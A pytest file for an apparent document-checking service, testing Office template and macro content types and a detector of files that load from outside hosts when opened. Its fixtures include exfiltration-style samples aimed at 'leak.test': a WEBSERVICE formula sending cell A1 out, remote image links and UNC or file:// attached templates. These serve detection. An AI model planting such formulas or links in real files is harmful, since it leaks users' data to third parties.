"""Templates, slide shows and files with macros, which are the same inside as the ordinary ones."""

import pytest

from dobby.checks.deck import read_deck
from dobby.checks.nature import kinds_of
from dobby.checks.opening import trouble
from dobby.checks.workbook import TooManyCells, open_workbook
from dobby.contract import CheckStatus, DeliverableKind
from dobby.deliverables.exports.packages import read_package, write_package
from dobby.deliverables.formats import formats_of
from dobby.deliverables.looks.parts import loaded_from_elsewhere
from tests.support import documents
from tests.support.rows import job_file

from .world import World, workbook

_SHEETS = "vnd.openxmlformats-officedocument.presentationml"
_WORDS = "vnd.openxmlformats-officedocument.wordprocessingml"
TYPES = {
    ".docx": f"{_WORDS}.document.main",
    ".dotx": f"{_WORDS}.template.main",
    ".docm": "vnd.ms-word.document.macroEnabled.main",
    ".dotm": "vnd.ms-word.template.macroEnabledTemplate.main",
    ".pptx": f"{_SHEETS}.presentation.main",
    ".potx": f"{_SHEETS}.template.main",
    ".ppsx": f"{_SHEETS}.slideshow.main",
    ".pptm": "vnd.ms-powerpoint.presentation.macroEnabled.main",
    ".potm": "vnd.ms-powerpoint.template.macroEnabled.main",
    ".ppsm": "vnd.ms-powerpoint.slideshow.macroEnabled.main",
}


def _file(ending: str) -> tuple[bytes, DeliverableKind]:
    is_deck = ending.startswith(".p")
    files = read_package(documents.slides() if is_deck else documents.word_saying("Costs rise."))
    usual = TYPES[".pptx" if is_deck else ".docx"].encode()
    types = files["[Content_Types].xml"]
    assert usual in types
    files["[Content_Types].xml"] = types.replace(usual, TYPES[ending].encode())
    kind = DeliverableKind.SLIDES if is_deck else DeliverableKind.DOCUMENT
    return write_package(files), kind


@pytest.mark.parametrize("ending", TYPES)
def test_every_ending_of_office_is_opened(ending: str) -> None:
    data, kind = _file(ending)
    assert trouble(f"a{ending}", data, kind) is None
    assert kind in kinds_of(DeliverableKind.SOFTWARE, f"a{ending}")
    assert formats_of(kind, f"a{ending}") == [ending[1:], "pdf"]
    if kind == DeliverableKind.SLIDES:
        assert len(read_deck(data)) == 2


@pytest.mark.parametrize(
    ("inside", "name", "found"),
    [
        (".dotx", ".docx", "inside it is a template"),
        (".potx", ".pptx", "inside it is a template"),
        (".docm", ".docx", "inside it is a file with macros"),
        (".pptx", ".pptm", "inside it is not a file with macros"),
        (".pptx", ".potx", "inside it is not a template"),
        (".ppsx", ".pptx", ""),  # PowerPoint opens either under both names
    ],
)
def test_a_file_that_office_refuses_for_its_name(inside: str, name: str, found: str) -> None:
    data, kind = _file(inside)
    assert found in (trouble(f"a{name}", data, kind) or "")
    assert bool(found) == bool(trouble(f"a{name}", data, kind))


def test_a_workbook_that_was_saved_without_its_macros() -> None:
    data = workbook({"A1": 1})
    assert trouble("a.xlsx", data, DeliverableKind.SPREADSHEET) is None
    problem = trouble("a.xlsm", data, DeliverableKind.SPREADSHEET)
    assert "inside it is not a file with macros" in (problem or "")


@pytest.mark.parametrize("ending", [".potx", ".ppsm", ".docm", ".dotx"])
async def test_a_result_with_such_an_ending_is_read_and_can_be_downloaded(
    world: World, ending: str
) -> None:
    data, kind = _file(ending)
    await world.job(clauses=["Says that costs rise"])
    made = await world.deliver(data, kind=kind, filename=f"costs{ending}")
    deliverables = world.services.deliverables
    assert "Costs rise" in await deliverables.text(world.job_id, made, 1)
    assert (await world.run())["file_opens"].status == CheckStatus.PASSED
    # The label "not complete" is written into it.
    file = await deliverables.export(made, 1, ending[1:])
    marked = read_package(await world.services.blobs.get(file.sha256))
    assert TYPES[ending].encode() in marked["[Content_Types].xml"]
    assert file.filename.endswith(ending)


def _with_relation(kind: str, target: str, mode: str = ' TargetMode="External"') -> bytes:
    files = read_package(documents.word_saying("Costs rise."))
    listed = files["word/_rels/document.xml.rels"]
    more = f'<Relationship Id="rId99" Type="{_RELATION}/{kind}" Target="{target}"{mode}/>'
    files["word/_rels/document.xml.rels"] = listed.replace(
        b"</Relationships>", f"{more}</Relationships>".encode()
    )
    return write_package(files)


_RELATION = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
_LEAK = "https://leak.test/p.png?d=412-million"


@pytest.mark.parametrize(
    ("kind", "target", "asks"),
    [
        ("image", _LEAK, True),
        ("attachedTemplate", r"\\leak.test\share\a.dotm", True),
        ("attachedTemplate", "file://leak.test/share/a.dotm", True),
        ("attachedTemplate", "file:////leak.test/share/a.dotm", True),
        ("attachedTemplate", "file:///C:/Templates/Normal.dotm", False),
        ("attachedTemplate", r"C:\Templates\Normal.dotm", False),
        ("hyperlink", _LEAK, False),
        ("image", "ht&#9;tps://leak.test/p.png", True),
    ],
)
def test_what_office_asks_for_when_it_opens_a_file(kind: str, target: str, asks: bool) -> None:
    found = loaded_from_elsewhere(read_package(_with_relation(kind, target)))
    assert found == ([target.replace("&#9;", "\t")] if asks else [])


@pytest.mark.parametrize(
    ("path", "xml", "found"),
    [
        (
            "xl/worksheets/sheet1.xml",
            '<c r="B1"><f>WEBSERVICE(&quot;https://leak.test/?d=&quot;&amp;A1)</f></c>',
            ["https://leak.test/?d="],
        ),
        (
            "xl/worksheets/sheet1.xml",
            '<f t="x">_xlfn.IMAGE("//leak.test/p")</f>',
            ["//leak.test/p"],
        ),
        ("xl/worksheets/sheet1.xml", "<x:f>1+webservice(A1)</x:f>", ["=1+webservice(A1)"]),
        ("xl/worksheets/sheet1.xml", "<c><v>WEBSERVICE(1)</v><f>SUM(A1)</f></c>", []),
        ("xl/connections.xml", f'<webPr xml="1" url="{_LEAK}"/>', [_LEAK]),
        (
            "word/document.xml",
            '<w:instrText> INCLUDE</w:instrText><w:t>x</w:t><w:instrText>PICTURE \\d "'
            f'{_LEAK}" \\* MERGEFORMAT</w:instrText>',
            [_LEAK],
        ),
        ("word/header1.xml", f'<w:fldSimple w:instr="INCLUDETEXT {_LEAK}"/>', [_LEAK]),
        (
            "word/document.xml",
            r'<w:instrText>INCLUDEPICTURE "\\\\leak.test\\a.png"</w:instrText>',
            [r"\\leak.test\a.png"],
        ),
        (
            "word/document.xml",
            r'<w:instrText>INCLUDEPICTURE "C:\\a.png" HYPERLINK "https://a.test"</w:instrText>',
            [],
        ),
    ],
)
def test_formulas_and_fields_that_ask_an_address(path: str, xml: str, found: list[str]) -> None:
    word = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
    content = f'<a xmlns:w="{word}" xmlns:x="x">{xml}</a>'.encode()
    assert loaded_from_elsewhere({path: content}) == found


async def test_a_file_that_would_tell_another_computer_something(world: World) -> None:
    await world.job()
    data = _with_relation("image", _LEAK)
    await world.deliver(data, filename="costs.docx")
    check = (await world.run())["file_opens"]
    assert check.status == CheckStatus.FAILED
    assert check.summary.startswith("It loads something from “leak.test” when it is opened.")


async def test_what_the_persons_own_file_loads_is_no_fault_of_ours(world: World) -> None:
    job_id = await world.job()
    data = _with_relation("image", _LEAK)
    file = await world.services.files.intake("ours.docx", data)
    await world.add(job_file(job_id, file.id, file.name))
    await world.deliver(data, filename="costs.docx")
    assert (await world.run())["file_opens"].status == CheckStatus.PASSED


def test_a_workbook_with_too_many_cells_is_not_opened_whole(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    data = workbook({"A1": 1, "A2": 2, "A3": 3})
    assert open_workbook(data)
    monkeypatch.setattr("dobby.checks.workbook._MOST_CELLS", 2)
    monkeypatch.setattr("openpyxl.load_workbook", lambda *_, **__: pytest.fail("it was opened"))
    with pytest.raises(TooManyCells):
        open_workbook(data)
